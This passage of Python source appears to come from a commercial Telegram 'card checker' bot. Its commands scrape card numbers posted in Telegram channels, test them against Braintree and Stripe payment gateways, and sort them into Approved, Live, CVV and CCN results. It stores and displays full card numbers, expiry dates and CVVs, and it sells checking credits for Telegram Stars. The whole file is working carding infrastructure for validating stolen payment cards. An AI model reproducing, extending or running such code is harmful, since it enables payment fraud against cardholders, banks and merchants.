<code>/autoscrape stop</code>

<b>Note:</b> Auto-scrape monitors channels in real-time and automatically checks new cards as they're posted."""
        await update.message.reply_text(help_text, parse_mode='HTML')
        return

    action = context.args[0].lower()

    if action == 'start':
        if len(context.args) < 2:
            await update.message.reply_text(
                "❌ <b>Missing channel!</b>\n\n"
                "Usage: <code>/autoscrape start [channel] [bin]</code>\n"
                "Example: <code>/autoscrape start ccchecker</code>",
                parse_mode='HTML'
            )
            return

        channel = context.args[1].replace('@', '')
        target_bin = context.args[2] if len(context.args) > 2 else None

        # Check proxy health before starting AutoScrape
        from utils.proxy_checker import check_proxy_health

        proxy_ok, proxy_msg = await check_proxy_health()

        if not proxy_ok:
            warning_msg = (
                "⚠️ **PROXY WARNING** ⚠️\n\n"
                f"{proxy_msg}\n\n"
                "❌ **Auto-Scrape cannot start**\n\n"
                "🔧 Please contact admin: @fathiazzam_proo\n"
                "⏰ Try again later when proxy is restored."
            )
            await update.message.reply_text(warning_msg, parse_mode='Markdown')
            return

        if not AUTO_SCRAPE_MANAGER or not AUTO_SCRAPE_MANAGER.running:
            # Get detailed error message if available
            error_details = ""
            if AUTO_SCRAPE_MANAGER and hasattr(AUTO_SCRAPE_MANAGER,
                                               'error_message') and AUTO_SCRAPE_MANAGER.error_message:
                error_details = f"\n\n<b>📋 Details:</b>\n<pre>{AUTO_SCRAPE_MANAGER.error_message}</pre>"
            else:
                error_details = "\n\nPlease contact admin to configure Telegram API credentials."

            await update.message.reply_text(
                f"❌ <b>Auto-Scrape Not Available</b>\n\n"
                f"Auto-scrape manager is not running.{error_details}",
                parse_mode='HTML'
            )
            return

        try:
            processing_msg = await update.message.reply_text(
                f"🚀 <b>Starting Auto-Scrape...</b>\n\n"
                f"📢 Channel: <code>@{channel}</code>\n" +
                (f"🎯 Target BIN: <code>{target_bin}</code>\n" if target_bin else "") +
                f"\n⏳ Please wait...",
                parse_mode='HTML'
            )

            session_id = await AUTO_SCRAPE_MANAGER.add_session(user_id, channel, target_bin)

            if session_id:
                await processing_msg.edit_text(
                    f"✅ <b>Auto-Scrape Started!</b>\n\n"
                    f"📡 Session ID: <code>{session_id}</code>\n"
                    f"📢 Channel: <code>@{channel}</code>\n" +
                    (f"🎯 Target BIN: <code>{target_bin}</code>\n" if target_bin else "") +
                    f"\n🔄 Monitoring for new cards...\n"
                    f"💡 Use <code>/autoscrape status</code> to check progress\n"
                    f"🛑 Use <code>/autoscrape stop</code> to stop",
                    parse_mode='HTML'
                )
                print(f"✅ User {user_id} started auto-scrape session {session_id} for @{channel}")
            else:
                await processing_msg.edit_text(
                    "❌ <b>Failed to Start Auto-Scrape</b>\n\n"
                    "Could not create auto-scrape session.\n"
                    "Please check the channel name and try again.",
                    parse_mode='HTML'
                )

        except Exception as e:
            await update.message.reply_text(
                f"❌ <b>Error</b>\n\n"
                f"Failed to start auto-scrape:\n"
                f"<code>{str(e)[:200]}</code>",
                parse_mode='HTML'
            )
            print(f"❌ Auto-scrape error for user {user_id}: {e}")

    elif action == 'stop':
        try:
            sessions = await asyncio.to_thread(get_user_auto_scrape_sessions, user_id)

            if not sessions:
                await update.message.reply_text(
                    "❌ <b>No Active Sessions</b>\n\n"
                    "You don't have any active auto-scrape sessions.",
                    parse_mode='HTML'
                )
                return

            # Stop all sessions in database
            await asyncio.to_thread(stop_user_auto_scrape_sessions, user_id)

            # Stop sessions in manager
            if AUTO_SCRAPE_MANAGER:
                for session in sessions:
                    await AUTO_SCRAPE_MANAGER.remove_session(session['id'])

            await update.message.reply_text(
                f"✅ <b>Auto-Scrape Stopped!</b>\n\n"
                f"Stopped <code>{len(sessions)}</code> active session(s).",
                parse_mode='HTML'
            )
            print(f"🛑 User {user_id} stopped {len(sessions)} auto-scrape session(s)")

        except Exception as e:
            await update.message.reply_text(
                f"❌ <b>Error</b>\n\n"
                f"Failed to stop auto-scrape:\n"
                f"<code>{str(e)[:200]}</code>",
                parse_mode='HTML'
            )
            print(f"❌ Auto-scrape stop error for user {user_id}: {e}")

    elif action == 'status':
        # First check if AutoScrape is running
        if not AUTO_SCRAPE_MANAGER or not AUTO_SCRAPE_MANAGER.running:
            error_info = ""
            if AUTO_SCRAPE_MANAGER and hasattr(AUTO_SCRAPE_MANAGER,
                                               'error_message') and AUTO_SCRAPE_MANAGER.error_message:
                error_info = f"\n\n<b>📋 Error Details:</b>\n<pre>{AUTO_SCRAPE_MANAGER.error_message}</pre>"

            await update.message.reply_text(
                f"⚠️ <b>Auto-Scrape Manager Offline</b>\n\n"
                f"The auto-scrape manager is not running.{error_info}\n\n"
                f"💡 Contact admin to fix this issue.",
                parse_mode='HTML'
            )
            return

        try:
            sessions = await asyncio.to_thread(get_user_auto_scrape_sessions, user_id)

            if not sessions:
                await update.message.reply_text(
                    "📭 <b>No Active Sessions</b>\n\n"
                    "You don't have any active auto-scrape sessions.\n\n"
                    "Use <code>/autoscrape start [channel]</code> to start monitoring.",
                    parse_mode='HTML'
                )
                return

            from telegram import InlineKeyboardButton, InlineKeyboardMarkup

            # Send status for each session with interactive buttons
            for idx, session in enumerate(sessions, 1):
                session_id = session['id']
                channel = session.get('channel', 'Unknown')
                target_bin = session.get('target_bin')
                cards_checked = session.get('cards_checked', 0)
                started_at = session.get('started_at', 'Unknown')

                # Get card stats for this session
                from database import get_connection, release_connection
                conn = None
                stats = {'approved': 0, 'cvv': 0, 'ccn': 0, 'declined': 0, 'postal': 0}

                try:
                    conn = get_connection()
                    cursor = conn.cursor()

                    # Count cards by status
                    cursor.execute("""
                                   SELECT CASE
                                              WHEN UPPER(status) IN ('SUCCESS', 'APPROVED', 'LIVE') THEN 'approved'
                                              WHEN UPPER(status) = 'CVV' THEN 'cvv'
                                              WHEN UPPER(status) = 'CCN' THEN 'ccn'
                                              WHEN UPPER(status) IN ('FAILURE', 'DECLINED', 'DEAD') THEN 'declined'
                                              WHEN UPPER(status) = 'POSTALCODE' THEN 'postal'
                                              ELSE 'other'
                                              END as category,
                                          COUNT(*) as count
                                   FROM card_checks
                                   WHERE gateway = 'braintree_autoscrape' AND session_id = %s
                                   GROUP BY category
                                   """, [session_id])

                    for row in cursor.fetchall():
                        category, count = row
                        if category in stats:
                            stats[category] = count

                    cursor.close()
                    release_connection(conn)
                    conn = None

                except Exception as e:
                    print(f"⚠️ Error getting stats for session {session_id}: {e}")
                    if conn:
                        release_connection(conn)

                # Build message
                status_msg = f"<b>📊 Session #{idx} Status</b>\n\n"
                status_msg += f"📡 <b>ID:</b> <code>{session_id}</code>\n"
                status_msg += f"📢 <b>Channel:</b> <code>@{channel}</code>\n"
                if target_bin:
                    status_msg += f"🎯 <b>BIN:</b> <code>{target_bin}</code>\n"
                status_msg += f"✅ <b>Total Checked:</b> <code>{cards_checked}</code>\n"
                status_msg += f"⏰ <b>Started:</b> <code>{started_at}</code>\n\n"

                status_msg += f"<b>📈 Results:</b>\n"
                status_msg += f"✅ Approved: <code>{stats['approved']}</code>\n"
                status_msg += f"💳 CVV: <code>{stats['cvv']}</code>\n"
                status_msg += f"🔒 CCN: <code>{stats['ccn']}</code>\n"
                status_msg += f"❌ Declined: <code>{stats['declined']}</code>\n"
                status_msg += f"📮 Postal: <code>{stats['postal']}</code>\n"

                # Create inline keyboard with buttons
                keyboard = [
                    [
                        InlineKeyboardButton(f"✅ Approved ({stats['approved']})",
                                             callback_data=f"autoscrape_view_{session_id}_approved"),
                        InlineKeyboardButton(f"💳 CVV ({stats['cvv']})",
                                             callback_data=f"autoscrape_view_{session_id}_cvv")
                    ],
                    [
                        InlineKeyboardButton(f"🔒 CCN ({stats['ccn']})",
                                             callback_data=f"autoscrape_view_{session_id}_ccn"),
                        InlineKeyboardButton(f"❌ Declined ({stats['declined']})",
                                             callback_data=f"autoscrape_view_{session_id}_declined")
                    ],
                    [
                        InlineKeyboardButton(f"📮 Postal ({stats['postal']})",
                                             callback_data=f"autoscrape_view_{session_id}_postal")
                    ]
                ]
                reply_markup = InlineKeyboardMarkup(keyboard)

                await update.message.reply_text(status_msg, parse_mode='HTML', reply_markup=reply_markup)

        except Exception as e:
            await update.message.reply_text(
                f"❌ <b>Error</b>\n\n"
                f"Failed to get status:\n"
                f"<code>{str(e)[:200]}</code>",
                parse_mode='HTML'
            )
            print(f"❌ Auto-scrape status error for user {user_id}: {e}")

    else:
        await update.message.reply_text(
            "❌ <b>Invalid Action</b>\n\n"
            "Valid actions: <code>start</code>, <code>stop</code>, <code>status</code>\n\n"
            "Use <code>/autoscrape</code> for help.",
            parse_mode='HTML'
        )


@authorized_only
async def redeem_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Redeem a code and get credits"""
    if len(context.args) < 1:
        await update.message.reply_text(
            "❌ <b>Invalid format!</b>\n\n"
            "Usage: <code>/redeem CODE</code>\n"
            "Example: <code>/redeem FA-ABC123</code>",
            parse_mode='HTML'
        )
        return

    code = context.args[0].upper().strip()
    user_id = update.effective_user.id

    # Check if code format is valid (FA-XXXXXX)
    if not code.startswith('FA-') or len(code) != 9:
        await update.message.reply_text(
            "❌ <b>Invalid code format!</b>\n\n"
            "Code must be in format: <code>FA-XXXXXX</code>",
            parse_mode='HTML'
        )
        return

    # Redeem the code
    result = await asyncio.to_thread(use_redeem_code, code, user_id)

    if result['success']:
        await update.message.reply_text(
            f"✅ <b>Code Redeemed Successfully!</b>\n\n"
            f"💰 Credits Added: <code>+{result['credits_added']}</code>\n"
            f"💳 New Balance: <code>{result['new_balance']}</code> credits\n\n"
            f"Thank you! 🎉",
            parse_mode='HTML'
        )
        print(f"✅ User {user_id} redeemed code {code} for {result['credits_added']} credits")
    else:
        error_msg = result['message']

        if error_msg == 'Code not found':
            await update.message.reply_text(
                "❌ <b>Invalid Code!</b>\n\n"
                "This code does not exist.\n"
                "Please check the code and try again.",
                parse_mode='HTML'
            )
        elif error_msg == 'Code already used':
            await update.message.reply_text(
                "❌ <b>Code Already Used!</b>\n\n"
                "This code has already been redeemed.\n"
                "Each code can only be used once.",
                parse_mode='HTML'
            )
        else:
            await update.message.reply_text(
                "❌ <b>Error!</b>\n\n"
                "An error occurred while redeeming the code.\n"
                "Please try again later.",
                parse_mode='HTML'
            )


@admin_only
async def codes_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """List all redeem codes (Admin only)"""
    codes = await asyncio.to_thread(get_all_redeem_codes)

    if not codes:
        await update.message.reply_text(
            "📋 <b>No Codes Found</b>\n\n"
            "No redeem codes have been created yet.",
            parse_mode='HTML'
        )
        return

    # Count active and used codes
    active_codes = [c for c in codes if c['used_by'] is None]
    used_codes = [c for c in codes if c['used_by'] is not None]

    msg = f"📋 <b>Redeem Codes</b>\n\n"
    msg += f"✅ Active: <code>{len(active_codes)}</code>\n"
    msg += f"❌ Used: <code>{len(used_codes)}</code>\n"
    msg += f"📦 Total: <code>{len(codes)}</code>\n\n"

    # Show last 20 codes
    msg += "<b>Recent Codes (Last 20):</b>\n"
    msg += "━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"

    for code in codes[:20]:
        status = "✅ Active" if code['used_by'] is None else f"❌ Used by @{code['used_by_username'] or 'Unknown'}"
        msg += f"<code>{code['code']}</code> - {code['credits']} credits\n"
        msg += f"  {status}\n\n"

    if len(codes) > 20:
        msg += f"\n... and {len(codes) - 20} more codes"

    await update.message.reply_text(msg, parse_mode='HTML')


@authorized_only
async def online_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Show online users count"""
    active_users = get_active_users_count()
    total_checks = get_total_active_checks()

    msg = f"👥 <b>Online Status</b>\n\n"
    msg += f"🟢 <b>Active Users:</b> <code>{active_users}</code>\n"
    msg += f"⚡ <b>Active Checks:</b> <code>{total_checks}</code>\n\n"

    if active_users == 0:
        msg += "💤 No users are currently checking cards."
    elif active_users == 1:
        msg += "🔥 1 user is currently checking cards!"
    else:
        msg += f"🔥 {active_users} users are checking cards simultaneously!"

    await update.message.reply_text(msg, parse_mode='HTML')


@authorized_only
async def buy_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Buy credits using Telegram Stars"""
    user_id = update.message.from_user.id

    # Show packages
    msg = "⭐ <b>Buy Credits with Telegram Stars</b>\n\n"
    msg += "Choose a package to purchase:\n\n"
    msg += "📦 <b>Available Packages:</b>\n"
    msg += "━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
    msg += "1️⃣ <b>Starter Pack</b>\n"
    msg += "   ⭐ 5 Stars = 50 Credits\n"
    msg += "   💰 Best for trying out\n\n"
    msg += "2️⃣ <b>Standard Pack</b>\n"
    msg += "   ⭐ 10 Stars = 100 Credits\n"
    msg += "   💰 Most popular\n\n"
    msg += "3️⃣ <b>Pro Pack</b>\n"
    msg += "   ⭐ 25 Stars = 300 Credits\n"
    msg += "   💰 Best value (+20% bonus!)\n\n"
    msg += "4️⃣ <b>Ultimate Pack</b>\n"
    msg += "   ⭐ 50 Stars = 700 Credits\n"
    msg += "   💰 Maximum value (+40% bonus!)\n\n"
    msg += "━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
    msg += "Select a package below to proceed with payment."

    # Create inline keyboard with packages
    keyboard = [
        [InlineKeyboardButton("⭐ 5 Stars → 50 Credits", callback_data="buy_5")],
        [InlineKeyboardButton("⭐ 10 Stars → 100 Credits", callback_data="buy_10")],
        [InlineKeyboardButton("⭐ 25 Stars → 300 Credits", callback_data="buy_25")],
        [InlineKeyboardButton("⭐ 50 Stars → 700 Credits", callback_data="buy_50")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)

    await update.message.reply_text(msg, parse_mode='HTML', reply_markup=reply_markup)


async def precheckout_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Answer pre-checkout query (required for payment flow)"""
    query = update.pre_checkout_query

    # Always approve (you can add validation here if needed)
    await query.answer(ok=True)
    print(f"✅ Pre-checkout approved for user {query.from_user.id}")


async def successful_payment_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle successful payment"""
    user_id = update.message.from_user.id
    payment_info = update.message.successful_payment

    # Extract payment details
    payment_id = payment_info.telegram_payment_charge_id
    total_amount = payment_info.total_amount  # Amount in Stars
    invoice_payload = payment_info.invoice_payload

    # Parse payload to get credits
    # Format: "credits_X" where X is the number of credits
    try:
        credits_to_add = int(invoice_payload.split('_')[1])
    except:
        credits_to_add = total_amount * 10  # Fallback: 1 star = 10 credits

    # Save payment to database
    await asyncio.to_thread(
        save_star_payment,
        user_id,
        payment_id,
        total_amount,
        credits_to_add,
        invoice_payload
    )

    # Add credits to user account
    await asyncio.to_thread(add_credits, user_id, credits_to_add)

    # Get new balance
    new_balance = await asyncio.to_thread(get_user_credits, user_id)

    # Send confirmation message
    msg = "✅ <b>Payment Successful!</b>\n\n"
    msg += f"⭐ <b>Stars Paid:</b> <code>{total_amount}</code>\n"
    msg += f"💳 <b>Credits Added:</b> <code>{credits_to_add}</code>\n"
    msg += f"💰 <b>New Balance:</b> <code>{new_balance}</code> credits\n\n"
    msg += "🎉 Thank you for your purchase!\n"
    msg += "You can now check cards using your credits.\n\n"
    msg += "━━━━━━━━━━━━━━━━━━━━━━━━━\n"
    msg += "♛ <b>FATHI AZZAM</b> ♛"

    await update.message.reply_text(msg, parse_mode='HTML')

    print(f"✅ Payment processed: User {user_id} bought {credits_to_add} credits for {total_amount} stars")


async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    Handle button clicks for gateway selection and card details display
    """
    query = update.callback_query
    user_id = query.from_user.id

    # Check maintenance mode (admin bypass)
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        try:
            await query.answer("Bot is under maintenance. Try again later.", show_alert=True)
        except:
            pass
        return

    try:
        await query.answer()
    except Exception as e:
        print(f"⚠️ Could not answer callback query (likely expired): {e}")

    data = query.data
    print(f"🔍 Button clicked! callback_data: {data}")

    # Handle buy credits buttons
    if data.startswith("buy_"):
        stars_amount = int(data.replace("buy_", ""))

        # Define packages: stars → credits
        packages = {
            5: 50,
            10: 100,
            25: 300,
            50: 700
        }

        credits_amount = packages.get(stars_amount, stars_amount * 10)

        # Create invoice
        from telegram import LabeledPrice

        title = f"{credits_amount} Credits Package"
        description = f"Purchase {credits_amount} credits for {stars_amount} Telegram Stars"
        payload = f"credits_{credits_amount}"
        currency = "XTR"  # Telegram Stars
        prices = [LabeledPrice(label=f"{credits_amount} Credits", amount=stars_amount)]

        try:
            await context.bot.send_invoice(
                chat_id=query.message.chat_id,
                title=title,
                description=description,
                payload=payload,
                provider_token="",  # Empty for Stars
                currency=currency,
                prices=prices,
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton(text="Pay ⭐", pay=True)
                ]])
            )

            await query.answer("✅ Invoice sent! Click 'Pay ⭐' to complete purchase.")
            print(f"📧 Invoice sent: {stars_amount} stars → {credits_amount} credits")
        except Exception as e:
            print(f"❌ Error sending invoice: {e}")
            await query.answer("❌ Error sending invoice. Please try again.", show_alert=True)

        return

    if data.startswith("gateway_"):
        # Parse gateway code and card key from callback_data
        # Format: gateway_{gateway_code}_card_{card_key}
        if "_card_" in data:
            parts = data.split("_card_")
            gateway_code = parts[0].replace("gateway_", "")
            card_key = parts[1]
        else:
            # Fallback for old format (backward compatibility)
            gateway_code = data.replace("gateway_", "")
            user_id = query.from_user.id
            card_key = str(user_id)

        if card_key not in PENDING_CARDS:
            await query.message.reply_text(
                "❌ No pending card found. Please send a card again.",
                parse_mode='Markdown'
            )
            return

        card_input = PENDING_CARDS[card_key]
        del PENDING_CARDS[card_key]

        gateway = registry.get(gateway_code)
        if not gateway:
            await query.message.reply_text(
                f"❌ Invalid gateway: {gateway_code}",
                parse_mode='Markdown'
            )
            return

        # Don't edit message here - process_card_with_gateway will handle it

        class CallbackUpdate:
            def __init__(self, callback_query, card_input):
                self.effective_user = callback_query.from_user
                self.message = callback_query.message
                self.callback_query = callback_query
                self.card_input = card_input

        callback_update = CallbackUpdate(query, card_input)
        await process_card_with_gateway(callback_update, card_input, gateway_code)
        return

    if data.startswith("bulk_"):
        gateway_code = data.replace("bulk_", "")
        user_id = query.from_user.id

        if user_id not in PENDING_BULK_FILES:
            await query.message.reply_text(
                "❌ No pending bulk file found. Please upload a file again.",
                parse_mode='Markdown'
            )
            return

        bulk_data = PENDING_BULK_FILES.pop(user_id, None)
        if not bulk_data:
            await query.message.reply_text(
                "❌ Bulk file data expired. Please upload a file again.",
                parse_mode='Markdown'
            )
            return

        gateway = registry.get(gateway_code)
        if not gateway:
            await query.message.reply_text(
                f"❌ Invalid gateway: {gateway_code}",
                parse_mode='Markdown'
            )
            return

        await bulk_data['status_msg'].edit_text(
            f"╔═══════════════════════════╗\n"
            f"║   ⚡ **PROCESSING STARTED**   ║\n"
            f"╚═══════════════════════════╝\n\n"
            f"Gateway: `{gateway.name}`\n"
            f"📊 Total Cards: `{len(bulk_data['valid_cards'])}`\n"
            f"⏳ Status: **Processing...**\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━",
            parse_mode='Markdown'
        )

        QUEUE_STATUS[user_id] = {
            'status': 'processing',
            'total_cards': len(bulk_data['valid_cards']),
            'processed': 0
        }

        print(
            f"🚀 [BULK] User {user_id} starting {gateway.name} gateway with {len(bulk_data['valid_cards'])} cards (concurrent mode)")

        asyncio.create_task(
            process_bulk_cards(
                bulk_data['update'],
                bulk_data['valid_cards'],
                bulk_data['status_msg'],
                gateway_code
            )
        )

        return

    print(f"📦 Current cache keys: {list(BULK_RESULTS_CACHE.keys())}")

    if data.startswith("view_"):
        parts = data.split("_", 1)
        if len(parts) >= 2:
            remaining = parts[1]

            last_underscore = remaining.rfind("_")
            if last_underscore != -1:
                session_id = remaining[:last_underscore]
                category = remaining[last_underscore + 1:]

                print(f"🔑 Extracted session_id: {session_id}")
                print(f"📁 Extracted category: {category}")

                if session_id in BULK_RESULTS_CACHE:
                    print(f"✅ Session found in cache!")
                    cards = BULK_RESULTS_CACHE[session_id].get(category, [])
                    print(f"📊 Cards in this category: {len(cards)}")

                    if cards:
                        category_names = {
                            'approved': '✅ Approved',
                            'live': '💳 LIVE',
                            'declined': '❌ Declined',
                            'postal_code': '📮 Postal Code',
                            'error': '⚠️ Errors'
                        }

                        title = category_names.get(category, 'Cards')

                        # Build combined message with all cards
                        # Limit to 5 cards to avoid Telegram's 4096 character limit
                        max_display = 5
                        combined_msg = f"╔══════════════════════════╗\n"
                        combined_msg += f"  {title} - {len(cards)} cards\n"
                        combined_msg += f"╚══════════════════════════╝\n\n"

                        for idx, card_info in enumerate(cards[:max_display], 1):
                            if isinstance(card_info, dict):
                                full_result = card_info.get('full_result', {})
                                gateway_code = card_info.get('gateway_code', 'unknown')

                                if full_result:
                                    # Extract data from full_result
                                    bin_info = full_result.get('bin_info', {})
                                    status = full_result.get('status', 'Unknown')
                                    message = full_result.get('message', 'N/A')

                                    country = bin_info.get('country', 'Unknown')
                                    country_code = bin_info.get('country_code', '')
                                    brand = bin_info.get('brand', 'Unknown')
                                    card_type = bin_info.get('type', 'Unknown')
                                    category_type = bin_info.get('category', 'Unknown')
                                    bank = bin_info.get('bank', 'Unknown')

                                    country_flags = {
                                        'US': '🇺🇸', 'UK': '🇬🇧', 'CA': '🇨🇦', 'AU': '🇦🇺', 'DE': '🇩🇪', 'FR': '🇫🇷',
                                        'IT': '🇮🇹', 'ES': '🇪🇸', 'BR': '🇧🇷', 'MX': '🇲🇽', 'IN': '🇮🇳', 'CN': '🇨🇳',
                                        'JP': '🇯🇵', 'KR': '🇰🇷', 'RU': '🇷🇺', 'SA': '🇸🇦', 'AE': '🇦🇪', 'EG': '🇪🇬',
                                        'ZA': '🇿🇦', 'NG': '🇳🇬', 'AR': '🇦🇷', 'CL': '🇨🇱', 'CO': '🇨🇴', 'PE': '🇵🇪',
                                        'NL': '🇳🇱', 'BE': '🇧🇪', 'CH': '🇨🇭', 'AT': '🇦🇹', 'SE': '🇸🇪', 'NO': '🇳🇴',
                                        'DK': '🇩🇰', 'FI': '🇫🇮', 'PL': '🇵🇱', 'TR': '🇹🇷', 'GR': '🇬🇷', 'PT': '🇵🇹',
                                        'IE': '🇮🇪', 'NZ': '🇳🇿', 'SG': '🇸🇬', 'MY': '🇲🇾', 'TH': '🇹🇭', 'VN': '🇻🇳',
                                        'PH': '🇵🇭', 'ID': '🇮🇩', 'PK': '🇵🇰', 'BD': '🇧🇩', 'IL': '🇮🇱', 'QA': '🇶🇦',
                                        'KW': '🇰🇼', 'OM': '🇴🇲', 'BH': '🇧🇭', 'JO': '🇯🇴', 'LB': '🇱🇧', 'MA': '🇲🇦',
                                        'TN': '🇹🇳', 'DZ': '🇩🇿', 'KE': '🇰🇪', 'GH': '🇬🇭', 'UG': '🇺🇬', 'TZ': '🇹🇿'
                                    }

                                    country_flag = country_flags.get(country_code, '🌍')
                                    status_emoji = "✅" if status in ["Approved", "Live"] else "❌"

                                    # Format based on gateway
                                    if gateway_code == 'stripe_auth':
                                        bank_display = bank if bank != 'Unknown' else 'N/A'

                                        info_parts = []
                                        if brand != 'Unknown':
                                            info_parts.append(brand.upper())
                                        if card_type != 'Unknown':
                                            info_parts.append(card_type.upper())
                                        if category_type != 'Unknown' and category_type != card_type:
                                            info_parts.append(category_type.title())

                                        card_info_display = ' • '.join(
                                            info_parts) if info_parts else 'BIN data not available'
                                        country_display = f"{country.upper()} {country_flag}" if country != 'Unknown' else 'N/A'

                                        # Customize status and response based on message type
                                        message_lower = message.lower()

                                        if 'challenge' in message_lower:
                                            display_status = '𝗢𝗧𝗣 ✅'
                                            display_response = 'Challenge Required !❌ !❌'
                                        elif 'attempted' in message_lower:
                                            display_status = 'attempted ✅'
                                            display_response = 'PASSED'
                                        elif 'succeeded' in message_lower:
                                            display_status = 'succeeded ✅'
                                            display_response = 'PASSED'
                                        else:
                                            display_status = f"{status} {status_emoji}"
                                            display_response = message

                                        combined_msg += f"""━━━━━━━━━━━━━━━━━━━━━━
🔑 • 𝗖𝗮𝗿𝗱 ⇾ {card_info.get('card', 'N/A')}
📡 • 𝗦𝘁𝗮𝘁𝘂𝘀 ⇾ {display_status}
💬 • 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 ⇾ {display_response}
━━━━━━━━━━━━━━━━━━━━━━
🏦 • 𝗜𝘀𝘀𝘂𝗲𝗿 ⇾ {bank_display}
💳 • 𝗜𝗻𝗳𝗼 ⇾ {card_info_display}
🌍 • 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 ⇾ {country_display}
━━━━━━━━━━━━━━━━━━━━━━
⚡️ • 𝗚𝗮𝘁𝗲𝘄𝗮𝘆 ⇾ STRIPE AUTH
━━━━━━━━━━━━━━━━━━━━━━\n\n"""
                                    else:
                                        # Other gateways (Braintree, etc.)
                                        bank_display = bank if bank != 'Unknown' else 'N/A'

                                        info_parts = []
                                        if brand != 'Unknown':
                                            info_parts.append(brand)
                                        if card_type != 'Unknown':
                                            info_parts.append(card_type)
                                        if category_type != 'Unknown' and category_type != card_type:
                                            info_parts.append(category_type)

                                        card_info_display = ' • '.join(
                                            info_parts) if info_parts else 'BIN data not available'
                                        country_display = f"{country} {country_flag}" if country != 'Unknown' else 'N/A'

                                        # Fix display for LIVE cards and Success
                                        result_type = card_info.get('result', '')
                                        display_message = message
                                        display_status = f"{status} {status_emoji}"

                                        # Fix display for Success (Braintree Approved)
                                        if status == 'Success' or result_type == 'Success':
                                            display_status = 'Approved ✅'
                                            display_message = 'Charged 5$ Successfully!'

                                        is_live = status == 'Live' or result_type in ['cvv', 'ccn', 'LIVE']

                                        if is_live and status != 'Success' and result_type != 'Success':
                                            display_status = 'Live ✅'

                                            if result_type == 'cvv' or 'insufficient funds' in message.lower():
                                                display_status = 'CVV ✅'
                                                display_message = 'Insufficient Funds ✅'
                                            elif result_type == 'ccn' or 'security code' in message.lower() or 'security number' in message.lower():
                                                display_status = 'CCN ✅'
                                                display_message = 'CVV Mismatch ✅'
                                            elif result_type == 'LIVE':
                                                display_message = 'Card Live ✅'

                                        combined_msg += f"""━━━━━━━━━━━━━━━━━━━━━━
🔑 • 𝗖𝗮𝗿𝗱 ⇾ {card_info.get('card', 'N/A')}
📡 • 𝗦𝘁𝗮𝘁𝘂𝘀 ⇾ {display_status}
💬 • 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲 ⇾ {display_message}
━━━━━━━━━━━━━━━━━━━━━━
🏦 • 𝗜𝘀𝘀𝘂𝗲𝗿 ⇾ {bank_display}
💳 • 𝗜𝗻𝗳𝗼 ⇾ {card_info_display}
🌍 • 𝗖𝗼𝘂𝗻𝘁𝗿𝘆 ⇾ {country_display}
━━━━━━━━━━━━━━━━━━━━━━
⚡️ • 𝗚𝗮𝘁𝗲𝘄𝗮𝘆 ⇾ {full_result.get('gateway', 'UNKNOWN').upper()}
━━━━━━━━━━━━━━━━━━━━━━\n\n"""
                                else:
                                    # Fallback if full_result not available
                                    card_text = card_info.get('card', 'N/A')
                                    result_text = card_info.get('result', 'Unknown')
                                    result_emoji = '✅' if result_text in ['Success', 'LIVE'] else '❌'
                                    combined_msg += f"`{idx}.` `{card_text}` {result_emoji} **{result_text}**\n"

                        if len(cards) > max_display:
                            combined_msg += f"\n➕ And {len(cards) - max_display} more cards"

                        # Send the combined message
                        await query.message.reply_text(combined_msg, parse_mode='Markdown')
                    else:
                        print(f"⚠️ No cards in category: {category}")
                        await query.message.reply_text("❌ No cards found in this category", parse_mode='Markdown')
                else:
                    print(f"❌ Session NOT found in cache!")
                    await query.message.reply_text("❌ Session expired. Please run the check again.",
                                                   parse_mode='Markdown')

    # Handle Auto-Scrape view buttons
    if data.startswith("autoscrape_view_"):
        # Format: autoscrape_view_{session_id}_{category}
        parts = data.split("_")
        if len(parts) >= 4:
            session_id = int(parts[2])  # Convert to integer
            category = parts[3]

            print(f"🔑 Auto-Scrape View: session_id={session_id}, category={category}")

            # Validate category first
            valid_categories = ['approved', 'cvv', 'ccn', 'declined', 'postal']
            if category.lower() not in valid_categories:
                error_msg = f"❌ **Invalid category**: '{category}'\n\n"
                error_msg += "This button appears to be from an old or corrupted message. "
                error_msg += "Please use the latest AutoScrape status message or restart AutoScrape."
                await query.message.reply_text(error_msg, parse_mode='Markdown')
                return

            # Query database for cards with gateway='braintree_autoscrape'
            from database import get_connection, release_connection
            from psycopg2.extras import RealDictCursor

            conn = None
            try:
                conn = get_connection()
                cursor = conn.cursor(cursor_factory=RealDictCursor)

                # Map category to status
                status_map = {
                    'approved': ['Success', 'Approved', 'LIVE'],
                    'cvv': ['CVV'],
                    'ccn': ['CCN'],
                    'declined': ['Failure', 'Declined', 'DEAD'],
                    'postal': ['PostalCode']
                }

                statuses = status_map.get(category.lower(), [])

                if statuses:
                    placeholders = ','.join(['%s'] * len(statuses))
                    query_sql = f"""
                        SELECT card_bin, card_last4, card_full, exp_month, exp_year, cvv, status, message, 
                               country, card_brand, card_type, card_category, bank, 
                               gateway, checked_at
                        FROM card_checks
                        WHERE gateway = 'braintree_autoscrape'
                        AND session_id = %s
                        AND UPPER(status) IN ({placeholders})
                        ORDER BY checked_at DESC
                        LIMIT 50
                    """
                    # Convert statuses to uppercase for comparison
                    upper_statuses = [s.upper() for s in statuses]
                    cursor.execute(query_sql, [session_id] + upper_statuses)

                    print(f"📊 Query executed for session {session_id}, category {category}, statuses: {upper_statuses}")
                    cards = cursor.fetchall()
                    print(f"📋 Found {len(cards)} cards")

                    cursor.close()
                    release_connection(conn)
                    conn = None

                    if cards:
                        print(f"✅ Building message for {len(cards)} cards...")
                        category_names = {
                            'approved': 'Approved ✅',
                            'cvv': 'CVV ✅',
                            'ccn': 'CCN ✅',
                            'declined': 'Declined ❌',
                            'postal': 'Postal Code ❌'
                        }

                        title = category_names.get(category, 'Cards')

